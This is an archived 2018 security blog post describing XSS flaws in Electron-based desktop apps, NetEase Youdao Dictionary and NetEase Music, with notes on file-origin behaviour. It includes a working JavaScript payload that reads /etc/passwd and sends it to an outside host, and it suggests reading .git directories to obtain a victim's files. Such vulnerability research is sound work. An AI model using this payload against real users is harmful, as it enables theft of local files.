---
title: SOME INTERESTING THINGS IN ELECTRON(Essays)
author: magicbluech
blog_name: 蓝知 | 蓝知更鸟 是种蓝背红胸的美丽小鸟。
blog_url: https://magicbluech.github.io/
source_url: https://magicbluech.github.io/2018/06/22/SOME-INTERESTING-THINGS-IN-ELECTRON
published_at: '2018-06-22'
archived_at: '2027-01-02'
category: 01-web-security
tags: []
summary: '[+] Author:MagicBlue [+] Team: NeSE security team [+] From: <https://magicbluech.github.io> [+] Create: 2018-06-22
  Recently, I was studying lambda(function as a...'
license: 版权归原作者所有
content_hash: sha256:f7d9379e5b9dad406649a39a05a729376dd8b5bef9530f7914d5310639acf3b7
---

> **原文标题**：SOME INTERESTING THINGS IN ELECTRON(Essays)
> **作者 / 博客**：magicbluech（[蓝知 | 蓝知更鸟 是种蓝背红胸的美丽小鸟。](https://magicbluech.github.io/)）
> **原文链接**：<https://magicbluech.github.io/2018/06/22/SOME-INTERESTING-THINGS-IN-ELECTRON>
> **发布日期**：2018-06-22 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[+] Author:MagicBlue
[+] Team: NeSE security team
[+] From: <https://magicbluech.github.io>
[+] Create: 2018-06-22

#### Introduction

Recently, I was studying lambda(function as a service) and Machine Learning, and I will share with you the case of security.
Today I will share two sweet foods about electron.

“If you can build a website, you can build a desktop app. Electron is a framework for creating native applications with web technologies like JavaScript, HTML, and CSS. It takes care of the hard parts so you can focus on the core of your application.”

#### XSS In NetEase Youdao Dictionary

The first case was when I used a dictionary to look up words. NetEase Youdao dictionary has a built-in browser, we can drag files into it. We can drag an html file into it. This led to the XSS vulnerability. It’s really interesting.

```javascript
<script>
 prompt(1,document.location.href)
</script>
```

![demo1](http://p0a5v6dfs.bkt.clouddn.com/demo1.gif)

![](http://p0a5v6dfs.bkt.clouddn.com/15295869214299.jpg)

We can see that it is under the file origin. So we try to read other files on the computer

```javascript
<script>

    const getFile = ()=>{

            fetch("/etc/passwd").then(res=>{
            return res.text()
        }).then(text=>{

        sendFile(text);
        })
    }

    const sendFile = (text)=>{
    fetch(`https://blue.exeye.io/?file=${encodeURIComponent(text)}`)
  }
  getFile();
</script>
```

![](http://p0a5v6dfs.bkt.clouddn.com/15295868828387.jpg)

This is very interesting because it is under modern browsers. The file domain name also follows the same origin policy. If it is under a modern browser such as chrome firefox safari. It is not allowed to read files across directories.

> chrome url file:// document.origin = null
>  firefox url file:// document.origin = undefined
>  safari url file:// document.origin = null

After we can read the victim’s file, we can read .git to read all the victim’s files in Mac OS.

#### XSS In Netease Music

NetEase cloud music was cracked by others using XSS vulnerabilities. Netease Cloud repaired part. In the process of my reverse of the client. I found a strict CSP strategy for developers to fix the program. Although developers fixed bugs, I found similar vulnerability.

![](http://p0a5v6dfs.bkt.clouddn.com/15295876814303.jpg)

I can’t bypass the CSP strategy.

#### In Conclusion

XSS not only exists in web pages, it also exists in the electron framework if you find an XSS application in the desktop. Try to find the privileged domain and determine if it is under the file domain. There may be RCE vulnerabilities in privileged domains and arbitrary read vulnerabilities may occur in the file domain.

There are also many XSS vulnerabilities that exist in desktop applications. Here only an attack surface is shown to everyone. This is just a dessert. Please wait for me to take the next study.

NetEase Youdao Dictionary Version: 2.3.1 (158)
Netease Music Version: 1.5.9 (622)
